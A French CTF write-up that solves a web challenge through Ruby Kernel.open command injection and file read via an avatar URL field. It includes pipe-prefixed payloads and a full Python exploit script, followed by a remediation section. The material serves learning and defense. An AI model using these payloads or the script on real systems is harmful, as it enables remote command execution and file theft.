---
title: "Hack The Holidays CTF 2026 : Opened (Web, RCE via Ruby open())"
description: "Un import d'avatar par URL transformé en exécution de commandes."
date: 2026-12-28 20:50:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, rce, ssrf, lfi, ruby]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / Injection de commande via Ruby Kernel.open |
| **Difficulté** | Medium |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{edd9ccd5a0378aad26043abbbc846115}` |
| **Résolu par** | **0xR3v3ng3r** |

---

### Le tristement célèbre Kernel.open de Ruby sur une entrée utilisateur

**Présentation.** Opened est un forum (thème « Portafilter », autour du café) écrit en Ruby. Il propose une fonctionnalité qui sonne tout de suite comme risquée : importer son avatar depuis une URL. « Le serveur va chercher une URL que je fournis » est le candidat idéal pour une SSRF, et selon l'implémentation, pour une LFI (lecture de fichiers) voire une RCE (exécution de commandes).

**Reconnaissance.** Après inscription et connexion, la page des réglages propose un champ « avatar URL » soumis via :

```
POST /settings/avatar     (champ: avatar_url)
```

L'application récupère la ressource pointée et réaffiche un retour (le contenu ou un message) dans la page de profil/réglages. Ce reflet est capital : si on détourne le mécanisme pour lire un fichier ou exécuter une commande, le résultat sera visible directement dans la réponse (exploitation in-band).

**La vulnérabilité : le `Kernel.open` de Ruby.** En Ruby, la méthode `open(...)` (`Kernel#open`) est tristement célèbre. Quand on lui passe une chaîne contrôlée par l'utilisateur, elle a deux comportements dangereux : si la chaîne ne commence pas par `http://` / `https://`, elle est traitée comme un chemin de fichier local, menant à une LFI ; et si la chaîne commence par le caractère pipe `|`, Ruby traite le reste comme une commande shell à exécuter, menant à une RCE.

![Le sink Kernel.open](/assets/img/posts/hack-the-holidays-2026/opened/fig1_sink.png){: .shadow .rounded-10 }

Ici, `avatar_url` arrive dans un `open(avatar_url)`. L'importeur est censé ne gérer que des URL HTTP, mais rien ne valide le schéma. On a donc les deux primitives.

**Exploitation.** On prouve d'abord l'exécution de commande : soumettre `avatar_url = |id` fait exécuter `id` par le shell et le retour est réaffiché :

```
avatar_url = |id
-> uid=... gid=... groups=...
```

L'exécution de commande arbitraire est confirmée. On lit ensuite le flag, deux chemins fonctionnent : la RCE avec `avatar_url = |cat /flag.txt`, ou la LFI avec `avatar_url = /flag.txt` (lecture directe du fichier, sans shell). Les deux renvoient le contenu du fichier dans la page.

![RCE / LFI et flag](/assets/img/posts/hack-the-holidays-2026/opened/fig2_flag.png){: .shadow .rounded-10 }

**Flag :** `WEBVERSE{edd9ccd5a0378aad26043abbbc846115}`

### Exploit final (script A vers Z)

`exploit.py` : inscription/connexion, `POST /settings/avatar` avec `|id` (preuve RCE), puis `|cat /flag.txt` / `/flag.txt`, extraction du flag réaffiché.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Opened" (Hack The Holiday's 2026, MEDIUM, ~ pts)
-------------------------------------------------------------------------
Forum "Portafilter". L'import d'avatar par URL (POST /settings/avatar, champ
avatar_url) finit dans le Kernel.open() de Ruby. Or Kernel.open traite une
valeur qui ne commence PAS par http:// comme un CHEMIN LOCAL, et une valeur
commencant par '|' comme une COMMANDE SHELL a executer. On a donc :
  - LFI  : avatar_url = "/flag.txt"   -> lit le fichier, reflete dans la page
  - RCE  : avatar_url = "|cat /flag.txt" (ou "|id") -> execute la commande

Usage : python exploit.py https://<instance>...  [login] [password]
"""
import sys, re, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
S = requests.Session()

def login_or_register():
    import random, string
    u = "u" + "".join(random.choices(string.ascii_lowercase+string.digits, k=7))
    S.post(BASE + "/register",
           data={"username": u, "email": u+"@ex.com", "password": "Passw0rd!123"},
           allow_redirects=True, timeout=20)
    S.post(BASE + "/login",
           data={"username": u, "password": "Passw0rd!123"},
           allow_redirects=True, timeout=20)
    return u

def set_avatar(value):
    S.post(BASE + "/settings/avatar", data={"avatar_url": value},
           allow_redirects=True, timeout=25)
    # la sortie de Kernel.open est refletee dans la page de profil / settings
    return S.get(BASE + "/settings", timeout=20).text

def main():
    print("[*] compte :", login_or_register())

    # 1) Preuve RCE : '|id' -> Kernel.open('|id') execute la commande
    out = set_avatar("|id")
    m = re.search(r"uid=\d+\([^)]+\)[^<\n]*", out)
    print("[*] RCE (|id) :", m.group(0) if m else "(voir /settings)")

    # 2) Lecture du flag
    for value in ["|cat /flag.txt", "/flag.txt"]:
        out = set_avatar(value)
        f = re.search(r"WEBVERSE\{[^}]+\}", out)
        print(f"[*] avatar_url={value!r:<18} -> {'FLAG!' if f else 'pas de flag'}")
        if f:
            print("\n[+] FLAG :", f.group(0)); return
    print("[-] flag non trouve (ajuster le chemin)")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analyse

**Le chemin d'attaque de A à Z.** Le forum permet d'importer un avatar depuis une URL. Le champ `avatar_url` est passé tel quel à la fonction `open` de Ruby (`Kernel#open`), qui interprète une valeur commençant par `|` comme une commande shell et une valeur sans schéma HTTP comme un chemin local. On soumet `|id` pour prouver l'exécution de commande, puis `|cat /flag.txt` (ou simplement `/flag.txt` en LFI) ; le retour de `open` étant réaffiché dans la page de profil, le contenu du flag apparaît directement dans la réponse.

**La logique derrière le challenge.** Le coeur du problème est l'utilisation de `Kernel#open` sur une entrée utilisateur, une injection de commande / SSRF / LFI (CWE-78 / CWE-918 / CWE-73) bien connue en Ruby. Le piège est que `open` a l'air anodin (« ouvrir une URL »), mais son comportement polymorphe (URL, fichier, ou commande via `|`) en fait une fonction extrêmement dangereuse dès qu'on ne contrôle pas strictement son argument. Le développeur a probablement voulu un simple « télécharge l'image à cette URL » sans réaliser qu'il ouvrait la porte à l'exécution de commandes. Le retour réaffiché transforme la faille en exploitation triviale et in-band.

**Comment corriger les failles.** Il ne faut jamais passer une entrée utilisateur à `Kernel#open`. Pour télécharger une ressource distante, utiliser un client HTTP explicite (`Net::HTTP`, `Faraday`, ou `open-uri` avec restrictions) qui n'accepte que les schémas `http`/`https`, après validation stricte de l'URL (schéma, hôte). Il faut en plus se prémunir contre la SSRF : interdire les adresses privées/loopback et les métadonnées cloud, résoudre puis vérifier l'IP cible. Côté durcissement, l'application devrait tourner sous un compte à privilèges minimaux, le flag ne devrait pas être lisible par le process web, et le retour d'un import ne devrait jamais réafficher le contenu brut récupéré. En résumé : valider le schéma et l'hôte, proscrire `open` « magique », et traiter tout import distant comme une opération sensible.

---

*Challenge résolu par **0xR3v3ng3r***
